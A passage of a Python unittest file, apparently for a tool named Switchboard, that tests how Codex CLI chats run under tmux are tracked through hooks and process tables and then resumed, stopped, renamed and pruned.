        self.assertEqual(rows[SID_Y]['bg_id'], run)
        r2 = self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 5, self.sb.codex_find(SID_X), runner=self.run)
        new = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r2["job"]}.result.json').read_text())
        self.assertEqual(self.sb.codex_argv(self.sb.codex_run_get(new['bg_id']), 'codex')[-2:], ['--', SID_X])
        self.assertTrue({run, new['bg_id']} <= self.run.alive)

    def under(self, *codex, wrapper=500):
        """From now on a hook runs under these codex programs, nearest first, all in one run's terminal: under its
        wrapper (500), or not (wrapper=1), as for one that was detached from it."""
        for x in self.sb.codex_runs():
            self.sb.codex_run_update(x['run'], {'pid': 500, 'pid_cmd': 'python3'})
        table, up = {500: {'ppid': 1, 'name': 'python3', 'tty': 'pts/1', 'age': 9, 'mb': 1}}, os.getpid()
        for pid in codex:
            table[up] = {'ppid': pid - 1, 'name': 'python3', 'tty': '?', 'age': 1, 'mb': 1} if up == os.getpid() else \
                {'ppid': pid - 1, 'name': 'codex', 'tty': 'pts/1', 'age': 1, 'mb': 1}
            table[pid - 1] = {'ppid': pid, 'name': 'sh', 'tty': '?', 'age': 1, 'mb': 1}
            up = pid
        table[up] = {'ppid': wrapper, 'name': 'codex', 'tty': 'pts/1', 'age': 1, 'mb': 1}
        self.sb.claude_procs = lambda: table

    def inside(self, run):
        """A second Codex, started inside the chat: `codex exec` runs hooks too, and has the chat's environment."""
        for ev in ('SessionStart', 'UserPromptSubmit', 'PermissionRequest', 'Stop', 'SessionEnd'):
            self.hook(ev, run, prompt='sub', session_id=SID_Y, tool_name='Bash', tool_input={'command': 'ls'})

    def test_a_codex_started_inside_a_chat_does_not_take_its_run(self):
        for why, env in (('Codex tells its shells which chat they are in', {'CODEX_THREAD_ID': SID_X}), ('an older one does not', {})):
            with self.subTest(why):
                self.setUp()
                self.add()
                r = self.start(name='Tests')
                run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
                self.under(4000)
                self.hook('SessionStart', run)
                self.hook('UserPromptSubmit', run, prompt='x')
                before, self.pings = self.sb.codex_run_get(run), []
                self.under(5000, 4000)
                self.hook_env = env
                self.inside(run)
                self.assertEqual(self.sb.codex_run_get(run), before)
                self.assertEqual(self.pings, [], 'nor does the server hear of it')
                self.under(4000)
                self.hook_env = {}
                rows = self.sb.codex_rows(NOW, alive={run})
                self.assertEqual([(x['sid'], x['status'], x['title']) for x in rows], [(SID_X, 'busy', 'Tests')])
                self.hook('PermissionRequest', run, tool_name='Bash', tool_input={'command': 'npm install'})
                self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['status'], 'waiting')
                self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 5, self.sb.codex_find(SID_X), runner=self.run)
                self.assertEqual(self.run.alive, {run}, 'it runs, so Resume starts no second copy')
                self.assertNotEqual(self.sb.rpc_codex('stop', {'sid': SID_X}, NOW + 5, self.sb.codex_find(SID_X), runner=self.run).get('note'),
                                    'not running')
                self.assertNotIn(run, self.run.alive)

    def test_a_codex_inside_that_is_heard_first(self):
        # `!codex exec` before the first message: the chat has no id yet, and must not get the other one's.
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(5000, 4000)
        self.hook_env = {'CODEX_THREAD_ID': SID_X}
        self.inside(run)
        self.assertIsNone(self.sb.codex_run_get(run).get('sid'))
        self.under(4000)
        self.hook_env = {}
        self.hook('UserPromptSubmit', run, prompt='x')
        self.assertEqual(self.sb.codex_run_get(run)['sid'], SID_X)

    def test_only_the_codex_right_under_the_wrapper_is_the_runs_own(self):
        # None of these is told which chat it is in (CODEX_THREAD_ID), as with an older Codex.
        for why, where in (('inside the one of the run, which has not spoken yet', dict(codex=(5000, 4000))),
                           ('detached, and the one of the run was never found', dict(codex=(5000,), wrapper=1))):
            with self.subTest(why):
                self.setUp()
                self.add()
                r = self.start(name='Tests')
                run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
                self.under(*where['codex'], wrapper=where.get('wrapper', 500))
                before, self.pings = self.sb.codex_run_get(run), []
                self.inside(run)
                self.assertEqual(self.sb.codex_run_get(run), dict(before, unclear=True))
                self.assertEqual(self.pings, [])
                self.under(4000)
                self.hook('UserPromptSubmit', run, prompt='x')
                self.assertEqual(self.sb.codex_run_get(run)['sid'], SID_X)
                self.assertEqual([(x['sid'], x['title']) for x in self.sb.codex_rows(NOW, alive={run})], [(SID_X, 'Tests')])

    def test_the_ways_codex_is_installed(self):
        """What stands between the wrapper and a hook, topmost first. npm's codex is a Node script (#!/usr/bin/env node)
        that turns into the native codex, or with an older Node starts it (@openai/codex 0.180.0, bin/codex.js). Volta's
        is a program of its own that goes by the name codex and stays (volta-core/src/run/executor.rs)."""
        for why, shim, chain in (('npm', False, ['codex']), ('npm, older Node', False, ['node', '/x/vendor/bin/codex']),
                                 ('npm, Node names itself so on Linux', False, ['MainThread', 'codex']),
                                 ('Volta', True, ['codex', 'codex']), ('Volta, older Node', True, ['/x/.volta/bin/codex', 'node', 'codex'])):
            with self.subTest(why):
                self.setUp()
                self.add()
                r = self.start()
                run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
                exe, prog = self.tmp / 'inst' / 'codex', self.tmp / 'inst' / ('volta-shim' if shim else 'codex.js')
                exe.parent.mkdir(exist_ok=True)
                prog.write_text('')
                exe.unlink(missing_ok=True)
                exe.symlink_to(prog)
                self.sb.codex_exe = lambda: str(exe)
                self.sb.claude_procs = lambda: {os.getpid(): {'ppid': 1, 'name': 'python3', 'age': 1}}

                def under(names):  # the wrapper is this program's own number in codex_run_main, so give it another here
                    table = {500: {'ppid': 1, 'name': 'python3', 'age': 9}}
                    for n, name in enumerate(names):
                        table[501 + n] = {'ppid': 500 + n, 'name': name, 'age': 8, 'tty': 'pts/1'}
                    table[os.getpid()] = {'ppid': 500 + len(names), 'name': 'python3', 'age': 1}
                    self.sb.claude_procs = lambda: table

                def codex(*a, **k):
                    self.sb.codex_run_update(run, {'pid': 500})
                    under(chain + ['sh'] + chain)  # one inside, heard first
                    self.hook('UserPromptSubmit', run, prompt='sub', session_id=SID_Y)
                    self.assertIsNone(self.sb.codex_run_get(run).get('sid'))
                    under(chain)
                    self.hook('UserPromptSubmit', run, prompt='x')
                    self.assertEqual(self.sb.codex_run_get(run).get('sid'), SID_X)
                    return subprocess.CompletedProcess(a, 0)
                self.assertEqual(self.sb.codex_run_main(run, io.StringIO(), codex), 0)

    def test_a_chat_whose_codex_cannot_be_told_stays_on_the_board(self):
        """A launcher of the user's own that is named codex and stays: which of the two is the chat's is not known."""
        self.add()
        logs = []
        self.sb.log = logs.append
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.assertEqual(self.sb.codex_rows(NOW, alive={run}), [], 'nothing has been heard of it yet')
        self.under(5000, 4000)
        for ev in ('SessionStart', 'UserPromptSubmit', 'Stop'):
            self.hook(ev, run, prompt='x')
        row, = self.sb.codex_rows(NOW, alive={run})
        self.assertRegex(row['sid'], self.sb.SID_RE)
        self.assertEqual((row['bg_id'], row['status'], row['title'], row['agent'], row['cwd']),
                         (run, 'idle', 'Tests', 'codex', self.sb.codex_run_get(run)['cwd']))
        self.assertIn('more than one program named codex', row['status_note'])
        self.assertEqual(len([x for x in logs if 'is not followed' in x]), 1, 'said once')
        self.assertEqual(self.sb.codex_rows(NOW + 90, alive={run})[0]['sid'], row['sid'])

        do = lambda verb, **k: self.sb.rpc_codex(verb, dict(k, sid=row['sid']), NOW + 5, self.sb.codex_find(row['sid']), runner=self.run)
        do('rename', name='Garden')
        self.assertEqual(self.sb.codex_rows(NOW, alive={run})[0]['title'], 'Garden')
        self.assertTrue(do('resume')['ok'], 'it runs: its terminal opens')
        self.assertEqual(self.run.alive, {run})
        for k in ({'fork': True}, {'relaunch': True}):
            with self.assertRaisesRegex(ValueError, "doesn't know this chat's id"):
                do('resume', **k)
        self.assertEqual(self.run.alive, {run}, 'nothing was ended for it')
        self.assertTrue(do('stop')['ok'])
        self.assertEqual(self.run.alive, set())
        self.sb.codex_run_update(run, {'status': 'stopped', 'ended': NOW + 5})
        row, = self.sb.codex_rows(NOW + 90, alive=set())
        self.assertEqual((row['status'], row['title'], row.get('status_note')), ('stopped', 'Garden', None))
        with self.assertRaisesRegex(ValueError, "doesn't know this chat's id"):
            do('resume')
        do('dismiss')
        self.assertEqual(self.sb.codex_rows(NOW + 90, alive=set()), [])

    def served(self, run):
        """The real server on the real helper's list and renames: (server, the chat as an app gets it, names sent)."""
        renames = []

        def machine(target, req, timeout):
            if req['verb'] == 'list':
                return {'ok': True, 'sessions': json.loads(json.dumps(self.sb.codex_rows(NOW, alive={run})))}
            if req['verb'] == 'rename':
                renames.append(req['name'])
                self.sb.need_name(req['name'])
                return self.sb.rpc_codex('rename', req, NOW, self.sb.codex_find(req['sid']), runner=self.run)
            return {'ok': True}
        state = Path(mkdtemp())
        fl = fleet.Fleet([{'name': 'desk', 'label': 'Desk', 'target': 'me@x', 'os': 'linux'}], machine, clock=lambda: NOW)
        app = server.App(fl, state_dir=state, web_dir=state, clock=lambda: NOW, cfg_dir=Path(mkdtemp()), pusher=lambda *a: None)
        app._refresh_soon = lambda *a, **k: None

        def shown():
            fl.poll()
            app.feat.threads.observe(fl.snapshot()['machines'])
            app._name_tries.clear()  # a minute later
            s, = app.get('/api/sessions')['machines'][0]['sessions']
            for t in [t for t in threading.enumerate() if t.name.endswith('(go)')]:
                t.join(5)
            return s
        return app, shown, renames

    def test_the_server_and_the_note_in_a_title(self):
        """Apps read status_note directly (#513) so titles stay plain, while legacy rename suffixes are still stripped."""
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        app, shown, renames = self.served(run)
        self.under(5000, 4000)
        self.inside(run)
        s = shown()
        self.assertEqual(s['title'], 'Tests')
        self.assertTrue(s.get('status_note'))
        with self.subTest('inside the server'):
            self.assertEqual([x['title'] for x in app.sessions()['machines'][0]['sessions']], ['Tests'])
        long = 'Garden ' + 'x' * 43
        for name, want in (('Garden', 'Garden'), ('Garden (status not followed)', 'Garden'), (long + ' (status not followed)', long)):
            with self.subTest(name=name):
                app.post('/api/action', {'machine': 'desk', 'sid': s['sid'], 'verb': 'rename', 'name': name})
                n = len(renames)
                self.assertEqual([shown()['title'] for _ in range(3)], [want] * 3)
                self.assertEqual((renames[-1], len(renames) - n, app.names()), (want, 0, {}), 'sent once, and let go')
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        s = shown()
        with self.subTest('followed again'):
            self.assertEqual((s['sid'], s['title'], s.get('status_note')), (SID_X, long, None))
        with self.subTest('This continues...'):
            self.assertEqual([(c['sid'], c['title']) for c in app.feat.threads.search()], [(SID_X, long)])

    def test_a_resumed_chat_renamed_while_not_followed(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.sb.codex_run_update(run, {'sid': SID_X, 'resume': SID_X})
        app, shown, _ = self.served(run)
        self.under(5000, 4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        s = shown()
        self.assertEqual(s['title'], 'Tests')
        self.assertTrue(s.get('status_note'))
        self.assertEqual([c['title'] for c in app.feat.threads.search()], ['Tests'])
        app.post('/api/action', {'machine': 'desk', 'sid': SID_X, 'verb': 'rename', 'name': 'Garden (status not followed)'})
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        self.assertEqual([shown()['title'] for _ in range(2)], ['Garden'] * 2, 'followed again, so no note')

    def test_a_chat_is_followed_again_once_its_codex_is_known(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(5000, 4000)
        self.inside(run)
        self.assertTrue(self.sb.codex_rows(NOW, alive={run})[0]['status_note'])
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        row, = self.sb.codex_rows(NOW, alive={run})
        self.assertEqual((row['sid'], row['title'], row['status'], row.get('status_note')), (SID_X, 'Tests', 'busy', None))

    def test_a_resumed_chat_whose_codex_cannot_be_told_says_so(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.sb.codex_run_update(run, {'sid': SID_X, 'resume': SID_X})
        self.under(5000, 4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        row, = self.sb.codex_rows(NOW, alive={run})
        self.assertEqual((row['sid'], row['title'], row['status']), (SID_X, 'Tests', 'idle'))
        self.assertTrue(row['status_note'])

    def test_a_shim_that_turned_into_codex_is_not_left_out(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.sb.codex_run_update(run, {'shim': True})
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        self.assertEqual(self.sb.codex_run_get(run).get('sid'), SID_X)

    def test_new_is_followed_after_codex_came_back_with_another_number(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(4000)
        self.hook('SessionStart', run)
        self.under(4500)  # it restarted itself, under the same wrapper
        self.hook('UserPromptSubmit', run, prompt='x')
        self.hook('SessionStart', run, session_id=SID_Y)
        self.assertEqual({x['sid']: (x['status'], x['title']) for x in self.sb.codex_rows(NOW, alive={run})},
                         {SID_X: ('stopped', 'Tests'), SID_Y: ('idle', 'Codex chat')})

    def test_a_wrappers_number_that_is_another_programs_says_nothing(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(4000)
        self.sb.claude_procs()[500]['name'] = 'zsh'
        self.hook('UserPromptSubmit', run, prompt='x')
        self.assertIsNone(self.sb.codex_run_get(run).get('sid'))

    def test_a_codex_inside_that_carries_on_the_same_chat(self):
        self.add()  # `codex exec resume <this chat>`: its end is not the end of the chat
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='x')
        self.under(5000, 4000)
        self.hook_env = {'CODEX_THREAD_ID': SID_X}
        self.hook('SessionEnd', run)
        self.assertEqual(self.sb.codex_run_get(run)['status'], 'busy')

    def test_new_moves_the_run_when_the_program_is_its_own(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(4000)
        self.hook('SessionStart', run)
        look = self.sb.claude_procs
        self.sb.claude_procs = dict  # nobody can say whose hook this is: the run stays, and the next one is asked again
        self.hook('SessionStart', run, session_id=SID_Y)
        self.assertEqual(self.sb.codex_run_get(run)['sid'], SID_X)
        self.sb.claude_procs = look
        self.hook('UserPromptSubmit', run, prompt='y', session_id=SID_Y)
        rows = {x['sid']: (x['status'], x['title']) for x in self.sb.codex_rows(NOW, alive={run})}
        self.assertEqual(rows, {SID_X: ('stopped', 'Tests'), SID_Y: ('busy', 'Codex chat')})

    def test_a_chat_starts_without_another_codexs_name_for_it(self):
        self.assertNotIn('CODEX_THREAD_ID', self.sb.codex_env_home(None, base={'CODEX_THREAD_ID': SID_X, 'PATH': '/usr/bin'}))

    def test_going_back_to_a_chat_in_the_same_terminal(self):
        self.add()
        r = self.start(name='Tests')
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('SessionStart', run)
        self.hook('SessionStart', run, session_id=SID_Y)
        self.hook('SessionStart', run)  # /resume of the first
        rows = {x['sid']: x for x in self.sb.codex_rows(NOW, alive={run})}
        self.assertEqual({k: (x['status'], x['title']) for k, x in rows.items()},
                         {SID_X: ('idle', 'Tests'), SID_Y: ('stopped', 'Codex chat')})
        self.assertEqual((rows[SID_X]['bg_id'], self.sb.codex_find(SID_X)['run']), (run, run))

    def procs(self, **pids):
        """What ps says: this process, and p<pid>=age in seconds."""
        out = {int(k[1:]): {'ppid': 1, 'name': 'codex', 'age': v, 'mb': 1, 'tty': 'pts/1'} for k, v in pids.items()}
        out[os.getpid()] = {'ppid': 1, 'name': 'python3', 'age': 5, 'mb': 1, 'tty': '?'}
        return out

    def test_a_terminal_chat_whose_program_is_gone_is_stopped(self):
        self.add()
        ran = {'pid': 4000, 'tty': True}
        self.sb.codex_program = lambda: dict(ran)
        for procs, up, want in ((self.procs(p4000=30), 9e6, 'busy'), ({}, 9e6, 'busy'), (None, 9e6, 'busy'),  # no answer is no news
                                (self.procs(), 9e6, 'stopped'),            # killed
                                (self.procs(p4000=30), 9e6, 'stopped')):   # and it stays that way
            if want == 'busy':
                self.hook('SessionStart')
                self.hook('UserPromptSubmit', prompt='hi')
            rows = self.sb.codex_rows(NOW + 20, alive=set(), procs=procs, up=up)
            self.assertEqual(rows[0]['status'], want)
        self.hook('UserPromptSubmit', prompt='hi')
        self.assertEqual(self.sb.codex_rows(NOW + 900, alive=set(), procs=self.procs(p4000=100), up=9e6)[0]['status'], 'stopped')  # its pid is another's
        self.hook('UserPromptSubmit', prompt='hi')
        taken = self.procs(p4000=5)
        taken[4000]['name'] = 'vim'  # another program has its number within the minute
        self.assertEqual(self.sb.codex_rows(NOW + 20, alive=set(), procs=taken, up=9e6)[0]['status'], 'stopped')
        ran['pid'] = None
        self.hook('UserPromptSubmit', prompt='hi')
        self.assertEqual(self.sb.codex_rows(NOW + 900, alive=set(), procs=self.procs(), up=9e6)[0]['status'], 'busy')  # not known
        self.assertEqual(self.sb.codex_rows(NOW + 900, alive=set(), procs=self.procs(), up=300)[0]['status'], 'stopped')  # a restart

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_a_terminal_chat_whose_program_is_gone_can_be_resumed(self):
        self.add()
        (self.chome('personal') / 'signed-in-marker').write_text('')
        self.sb.codex_program = lambda: {'pid': 4000, 'tty': True}
        self.sb.uptime_s = lambda: 9e6
        self.hook('UserPromptSubmit', prompt='hi')
        self.sb.claude_procs = lambda: self.procs(p4000=30)
        for verb, err in (('resume', ValueError), ('stop', self.sb.RpcError)):
            with self.assertRaises(err):
                self.sb.rpc_codex(verb, {'sid': SID_X}, NOW + 20, self.sb.codex_find(SID_X), runner=self.run)
        self.sb.claude_procs = self.procs
        self.assertEqual(self.sb.rpc_codex('stop', {'sid': SID_X}, NOW + 20, self.sb.codex_find(SID_X), runner=self.run)['note'], 'not running')
        self.assertTrue(self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 20, self.sb.codex_find(SID_X), runner=self.run)['ok'])

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_a_chat_that_ran_here_and_is_open_in_a_terminal_now(self):
        """Resumed by Switchboard, ended, then opened again with `codex resume` in the user's own terminal."""
        self.add()
        (self.chome('personal') / 'signed-in-marker').write_text('')
        self.sb.codex_program = lambda: {'pid': 4000, 'tty': True}
        self.sb.uptime_s = lambda: 9e6
        self.sb.claude_procs = lambda: self.procs(p4000=30)
        self.hook('UserPromptSubmit', prompt='hi')  # a terminal chat first
        self.hook('SessionEnd')
        find = lambda at: self.sb.codex_find(SID_X, at)
        rpc = lambda verb, at, **kw: self.sb.rpc_codex(verb, dict({'sid': SID_X}, **kw), at, find(at), runner=self.run)
        rows = lambda at: [(x['sid'], x['kind'], x['status']) for x in self.sb.codex_rows(at, alive=set(self.run.alive), procs=self.sb.claude_procs(), up=9e6)]
        rpc('rename', NOW, name='my chat')
        rpc('resume', NOW)
        run = next(iter(self.run.alive))
        self.sb.codex_run_update(run, {'created': NOW, 'pid': 500})
        there = self.sb.claude_procs
        self.under(4000)
        self.hook('UserPromptSubmit', run, prompt='more')
        self.sb.claude_procs = there
        self.assertEqual(rows(NOW + 1), [(SID_X, 'background', 'busy')])
        rpc('stop', NOW + 2)
        self.sb.codex_run_update(run, {'ended': NOW - 1})
        self.assertEqual(rows(NOW + 3), [(SID_X, 'background', 'stopped')])

        self.hook('SessionStart')
        self.assertEqual(rows(NOW + 4), [(SID_X, 'interactive', 'idle')])
        self.hook('UserPromptSubmit', prompt='and more')
        row = self.sb.codex_rows(NOW + 4, alive=set(), procs=self.sb.claude_procs(), up=9e6)[0]
        self.assertEqual((row['status'], row['title'], row['bg_id']), ('busy', 'my chat', None))
        started = len([c for c in self.run.calls if 'new-session' in c[0]])
        for verb, kw in (('resume', {}), ('resume', {'relaunch': True}), ('stop', {})):
            with self.assertRaisesRegex(Exception, 'open in a terminal'):
                rpc(verb, NOW + 5, **kw)
        self.assertEqual(len([c for c in self.run.calls if 'new-session' in c[0]]), started, 'no second Codex on the chat')
        rpc('rename', NOW + 5, name='better name')
        self.assertEqual(find(NOW + 5)['name'], 'better name')

        # its terminal closes: said by Codex, or seen because its program is gone
        for close in (lambda: self.hook('SessionEnd'), lambda: setattr(self.sb, 'claude_procs', self.procs)):
            self.hook('UserPromptSubmit', prompt='hi')
            self.assertEqual(rows(NOW + 6), [(SID_X, 'interactive', 'busy')])
            close()
            self.assertEqual(rows(NOW + 7), [(SID_X, 'background', 'stopped')])
            self.assertEqual((find(NOW + 7)['run'], find(NOW + 7)['name']), (run, 'better name'))
        self.assertTrue(rpc('resume', NOW + 8)['ok'])
        self.assertEqual(rows(NOW + 9)[0][1:], ('background', 'idle'))

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_only_a_codex_that_runs_there_makes_an_ended_chat_open(self):
        """Anything else, also when nobody can tell, leaves the chat stopped, so that it can be resumed."""
        self.add()
        (self.chome('personal') / 'signed-in-marker').write_text('')
        self.sb.uptime_s = lambda: 9e6
        self.sb._jput(self.sb._codex_run_path('a' * 20), {'run': 'a' * 20, 'sid': SID_X, 'account': 'personal', 'cwd': str(self.tmp),
                                                         'created': NOW - 90, 'ended': NOW - 50, 'status': 'stopped', 'name': 'mine'})
        here = self.procs(p4000=30)
        other = {**here, 4000: dict(here[4000], name='vim')}
        for what, ran, procs, is_open in (
                ('open there', {'pid': 4000, 'tty': True}, here, True),
                ("Codex's shared background server", {'pid': 4000, 'tty': False}, here, False),
                ('a program nobody could name', {'pid': None, 'tty': False}, here, False),
                ('another program with its number', {'pid': 4000, 'tty': True}, other, False),
                ('no list of programs', {'pid': 4000, 'tty': True}, None, False)):
            with self.subTest(what):
                self.sb.codex_program = lambda: dict(ran)
                self.sb.claude_procs = lambda: procs
                self.hook('SessionStart')
                self.hook('Stop')
                row, = self.sb.codex_rows(NOW + 5, alive=set(), procs=procs, up=9e6)
                self.assertEqual((row['kind'], row['status']), ('interactive', 'idle') if is_open else ('background', 'stopped'))
                self.assertEqual(row['title'], 'mine')
                rec = self.sb.codex_find(SID_X, NOW + 5)
                if is_open:
                    with self.assertRaisesRegex(ValueError, 'open in a terminal'):
                        self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 5, rec, runner=self.run)
                else:
                    self.assertIsNone(rec.get('ext'))
        self.assertTrue(self.sb.rpc_codex('resume', {'sid': SID_X}, NOW + 5, rec, runner=self.run)['ok'])

    def test_the_tidy_keeps_the_name_of_a_chat_that_is_open_in_a_terminal(self):
        self.add()
        self.sb.uptime_s = lambda: 9e7
        self.sb.codex_program = lambda: {'pid': 4000, 'tty': True}
        run = self.sb._codex_run_path('a' * 20)
        self.sb._jput(run, {'run': 'a' * 20, 'sid': SID_X, 'account': 'personal', 'created': NOW - 90, 'ended': NOW - 50, 'status': 'stopped', 'name': 'mine'})
        self.hook('SessionStart')
        late, here = NOW + 40 * 86400, self.procs(p4000=40 * 86400 + 30)
        for procs in (here, None):
            self.sb.claude_procs = lambda: procs
            self.sb.codex_prune(late)
        row, = self.sb.codex_rows(late, alive=set(), procs=here, up=9e7)
        self.assertEqual((row['title'], row['status']), ('mine', 'idle'))
        self.sb.claude_procs = self.procs  # closed
        self.sb.codex_prune(late)
        self.assertFalse(run.exists())

    def test_new_in_the_users_own_terminal(self):
        self.add()
        ran = {'pid': 4000, 'tty': True}
        self.sb.codex_program = lambda: dict(ran)
        self.hook('UserPromptSubmit', prompt='hi')
        self.hook('SessionStart', session_id=SID_Y)
        self.assertEqual({x['sid']: x['status'] for x in self.sb.codex_rows(NOW, alive=set())}, {SID_X: 'stopped', SID_Y: 'idle'})
        ran['tty'] = False  # Codex's background server holds many chats: another one starting says nothing
        self.hook('UserPromptSubmit', prompt='hi')
        self.hook('SessionStart', session_id=SID_Y)
        self.assertEqual({x['sid']: x['status'] for x in self.sb.codex_rows(NOW, alive=set())}, {SID_X: 'busy', SID_Y: 'idle'})

    def test_the_codex_a_hook_runs_under(self):
        table = {9: {'ppid': 8, 'name': 'python3', 'tty': '?'}, 8: {'ppid': 7, 'name': '/bin/sh', 'tty': '?'},
                 7: {'ppid': 6, 'name': '/opt/x/codex', 'tty': 'ttys001'}, 6: {'ppid': 1, 'name': 'node', 'tty': 'ttys001'}}
        self.assertEqual(self.sb.codex_program(table, 9), {'pid': 7, 'tty': True})
        table[7]['tty'] = '??'
        self.assertEqual(self.sb.codex_program(table, 9), {'pid': 7, 'tty': False})
        self.assertEqual(self.sb.codex_program({9: table[9]}, 9), {'pid': None, 'tty': False})

    def test_a_tmux_that_does_not_answer_changes_nothing(self):
        self.add()
        ask = self.sb.codex_alive
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.under(4000)  # its wrapper is 500
        self.hook('UserPromptSubmit', run, prompt='x')
        calls = []

        def slow(argv, **kw):
            calls.append(argv)
            raise self.sb.subprocess.TimeoutExpired('tmux', 10)
        self.sb.codex_alive = lambda runner=None: ask(slow)
        row = self.sb.codex_rows(NOW + 900)[0]
        self.assertEqual((row['sid'], row['status']), (SID_X, 'busy'))
        self.assertFalse(self.sb.codex_run_get(run).get('ended'))
        self.assertEqual(self.sb.codex_pids(), {500})  # the reaper still keeps it
        for verb in ('stop', 'dismiss', 'resume'):
            with self.assertRaises(self.sb.RpcError):
                self.sb.rpc_codex(verb, {'sid': SID_X, 'relaunch': verb == 'resume'}, NOW, self.sb.codex_find(SID_X))
        h = self.chome('personal')
        with self.assertRaises(self.sb.RpcError):
            self.sb.account_remove({'account': 'personal', 'delete': True}, NOW)
        with self.assertRaises(self.sb.RpcError):
            self.sb.codex_start({'folder': 'proj', 'account': 'personal'}, NOW, wait_sid=0)
        with self.assertRaises(self.sb.RpcError):
            self.sb.codex_budget_stop('personal')
        self.assertTrue(h.is_dir() and self.sb.codex_accounts())
        self.assertEqual({a for c in calls for a in c if a.endswith('-session') or a.endswith('-sessions')}, {'list-sessions'})
        self.assertEqual(len(self.sb.codex_runs()), 1)

    @unittest.skipIf(os.name == 'nt', 'uses tmux; Windows has a terminal of its own (test_codex_windows)')
    def test_what_tmux_says_when_nothing_runs(self):
        def said(rc, err, out=''):
            class R:
                returncode, stdout, stderr = rc, out, err
            return self.sb.codex_alive(lambda *a, **k: R())
        for err in ('no server running on /x/tmux.sock', 'error connecting to /x/tmux.sock (No such file or directory)'):
            self.assertEqual(self.sb.sure_codex(said(1, err)), set())
        self.assertEqual(self.sb.sure_codex(said(0, '', 'sb-' + 'a' * 20 + '\nother\n')), {'a' * 20})
        with self.assertRaises(self.sb.RpcError):
            self.sb.sure_codex(said(1, 'error connecting to /x/tmux.sock (Permission denied)'))

    def test_a_stop_tmux_did_not_do_is_not_written_down(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('UserPromptSubmit', run, prompt='x')

        def slow(argv, **kw):
            raise self.sb.subprocess.TimeoutExpired('tmux', 10)
        with self.assertRaises(self.sb.RpcError):
            self.sb.rpc_codex('stop', {'sid': SID_X}, NOW, self.sb.codex_find(SID_X), runner=slow)
        out = self.sb.codex_budget_stop('personal', runner=slow)
        self.assertEqual((out['stopped'], [f['bg_id'] for f in out['failed']]), ([], [run]))
        self.assertEqual(self.sb.codex_run_get(run)['status'], 'busy')

    def test_a_run_whose_tmux_is_gone_ends_and_goes_after_a_month(self):
        self.add()
        r = self.start()
        run = json.loads((self.tmp / 'sbhome' / 'queue' / f'{r["job"]}.result.json').read_text())['bg_id']
        self.hook('UserPromptSubmit', run, prompt='x')
        self.sb.codex_rows(NOW + 30, alive=set())  # one that was started a moment ago may not have its tmux yet
        self.assertFalse(self.sb.codex_run_get(run).get('ended'))
        self.sb.codex_rows(NOW + 90, alive=set())
        rec = self.sb.codex_run_get(run)
        self.assertEqual((rec['status'], rec['ended']), ('stopped', NOW))
        self.sb.codex_prune(NOW + 29 * 86400)
        self.assertTrue(self.sb.codex_run_get(run))
        self.sb.codex_prune(NOW + 31 * 86400)
        self.assertIsNone(self.sb.codex_run_get(run))

    def test_a_list_reads_only_what_changed(self):
        self.add()
        h, runs = self.chome('personal'), self.sb.codex_state() / 'runs'
        for i in range(150):
            run, sid = f'{i:020x}', f'{i:08x}-0000-0000-0000-000000000000'
            tp = rollout(h / 'sessions' / f'rollout-{sid}.jsonl', sid, str(self.root / 'proj'))
            os.utime(tp, (NOW - 9000 + i, NOW - 9000 + i))
